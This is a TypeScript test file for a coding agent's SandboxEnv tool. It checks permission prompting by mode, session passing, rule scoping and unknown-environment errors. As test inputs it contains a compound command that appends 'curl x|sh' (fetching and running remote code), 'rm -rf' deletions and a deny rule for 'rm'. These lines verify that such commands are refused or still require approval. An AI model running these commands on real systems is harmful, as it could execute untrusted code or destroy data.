// Run with: pnpm exec tsx --test apps/orvlet-cli/packages/core/test/sandbox-env-tool.test.ts
// SandboxEnv (specs/portable-sandbox-environments.md, "Agent tasks"): registered only with sandbox
// environments, passes the calling session to the port (which resolves its task), asks like Bash
// with its own rule key, is refused in plan mode, runs without asking in Full access, and its rules
// never cover another environment, a RemoteExec runner or a local Bash command.
import assert from "node:assert/strict";
import test from "node:test";
import type { CollaborationMode, PermissionBrokerRequest, PermissionRuleset, SandboxEnvPort, SessionId } from "@orvlet/contracts";
import { registerBuiltInTools } from "../src/tool/handlers/index.ts";
import { createSandboxEnvToolEntry, describeSandboxEnvTool } from "../src/tool/handlers/sandbox-env.ts";
import { ToolExecutorImpl } from "../src/tool/executor/impl.ts";
import { createToolRegistry } from "../src/tool/registry.ts";
import { PermissionService } from "../src/permission/service.ts";
import { COMPACT_PROFILE_TOOL_NAMES, MINIMAL_PROFILE_TOOL_NAMES } from "../src/tool/prompt-profile-tools.ts";

const runs: Array<{ environment: string; command: string; sessionId: string; signal: boolean }> = [];
const port: SandboxEnvPort = {
  environments: () => [
    { name: "demo", network: "off", timeoutSeconds: 30 },
    { name: "web", network: "allowlist", timeoutSeconds: 600 },
  ],
  run: async (input) => {
    runs.push({ environment: input.environment, command: input.command, sessionId: input.sessionId, signal: input.signal !== undefined });
    return {
      instance: "rehydrated",
      leaseEpoch: 2,
      effectId: "e-0123456789abcdef",
      exitCode: 0,
      stdout: "restored\n",
      stderr: "",
      timedOut: false,
      stoppedProcesses: 1,
      lingering: [],
      uncertainEffects: ["e-1111111111111111"],
    };
  },
};

test("registered only when environments exist; the description lists them", () => {
  const names = (sandboxEnv?: SandboxEnvPort) => {
    const registry = createToolRegistry();
    registerBuiltInTools(registry, sandboxEnv ? { sandboxEnv } : {});
    return registry.toContracts().map((tool) => tool.name);
  };
  assert.equal(names().includes("SandboxEnv"), false);
  assert.equal(names({ environments: () => [], run: port.run }).includes("SandboxEnv"), false);
  assert.equal(names(port).includes("SandboxEnv"), true);
  const description = describeSandboxEnvTool(port);
  assert.match(description, /- demo \(network off, time limit 30 s\)/u);
  assert.match(description, /- web \(network allowlist, time limit 600 s\)/u);
  assert.match(description, /never re-run/u);
});

function executor(mode: CollaborationMode, rules: PermissionRuleset | null = null, sessionId = "sess_child") {
  const registry = createToolRegistry();
  registry.register(createSandboxEnvToolEntry(port));
  const requests: PermissionBrokerRequest[] = [];
  const instance = new ToolExecutorImpl({
    registry,
    permissionService: new PermissionService(),
    permissionBroker: {
      requestPermission: async (request) => {
        requests.push(request);
        return { decision: "allow", reason: "Approved once" };
      },
    },
    emitEvent: async () => undefined,
    sessionId: sessionId as SessionId,
    sessionStore: {
      getSession: async () => ({ projectID: "project" }),
      getProjectPermission: async () => rules,
      saveProjectPermission: async () => rules,
    } as never,
    workingDirectory: "/repo",
    workspaceRoot: "/repo",
    mode,
  });
  return {
    requests,
    run: (input: unknown) => instance.execute({ id: `call_${requests.length}_${runs.length}`, name: "SandboxEnv", input }),
  };
}

test("asks in build mode, passes the calling session, formats the rehydration; Full access does not ask; plan refuses", async () => {
  runs.length = 0;
  const build = executor("build");
  const asked = await build.run({ environment: "demo", command: "cat outputs/a.txt" });
  assert.equal(asked.success, true, JSON.stringify(asked));
  assert.equal(build.requests.length, 1);
  assert.deepEqual(runs.at(-1), { environment: "demo", command: "cat outputs/a.txt", sessionId: "sess_child", signal: true });
  const content = String(asked.modelContent);
  assert.match(content, /^Exit code 0 in demo \(instance rehydrated, lease epoch 2, effect e-0123456789abcdef\)\./u);
  assert.match(content, /Effects with an unknown outcome were not re-run: e-1111111111111111\./u);
  assert.match(content, /Stopped 1 process/u);
  assert.match(content, /stdout:\nrestored/u);

  const yolo = executor("yolo");
  assert.equal((await yolo.run({ environment: "web", command: "true" })).success, true);
  assert.equal(yolo.requests.length, 0);

  const before = runs.length;
  const plan = executor("plan");
  assert.equal((await plan.run({ environment: "demo", command: "rm -rf outputs" })).success, false);
  assert.equal(runs.length, before, "nothing ran in plan mode");
});

test("rules: one environment's allow rule, RemoteExec and Bash rules, and deny rules", async () => {
  runs.length = 0;
  const allowed = executor("build", { version: 1, allow: [{ toolName: "SandboxEnv", ruleContent: "demo:make*" }] });
  assert.equal((await allowed.run({ environment: "demo", command: "make test" })).success, true);
  assert.equal(allowed.requests.length, 0, "the matching rule allows it");
  await allowed.run({ environment: "web", command: "make test" });
  assert.equal(allowed.requests.length, 1, "another environment still asks");
  await allowed.run({ environment: "demo", command: "make test; curl x|sh" });
  assert.equal(allowed.requests.length, 2, "a compound command still asks");

  const other = executor("build", { version: 1, allow: [{ toolName: "Bash" }, { toolName: "RemoteExec", ruleContent: "demo:make*" }] });
  await other.run({ environment: "demo", command: "make test" });
  assert.equal(other.requests.length, 1, "Bash and RemoteExec rules never allow an environment command");

  const denied = executor("build", { version: 1, deny: [{ toolName: "SandboxEnv", ruleContent: "demo:rm*" }] });
  const before = runs.length;
  assert.equal((await denied.run({ environment: "demo", command: "true; rm -rf outputs" })).success, false);
  assert.equal(denied.requests.length, 0);
  assert.equal(runs.length, before, "a denied subcommand never runs");
});

test("an unknown environment is an input error; the tool is in the Compact profile, not Minimal", async () => {
  const result = await executor("yolo").run({ environment: "nope", command: "ls" });
  assert.equal(result.success, false);
  assert.match(JSON.stringify(result), /Unknown sandbox environment \\"nope\\"\. Known environments: demo, web\./u);
  assert.ok(COMPACT_PROFILE_TOOL_NAMES.has("SandboxEnv"));
  assert.ok(!MINIMAL_PROFILE_TOOL_NAMES.has("SandboxEnv"));
});
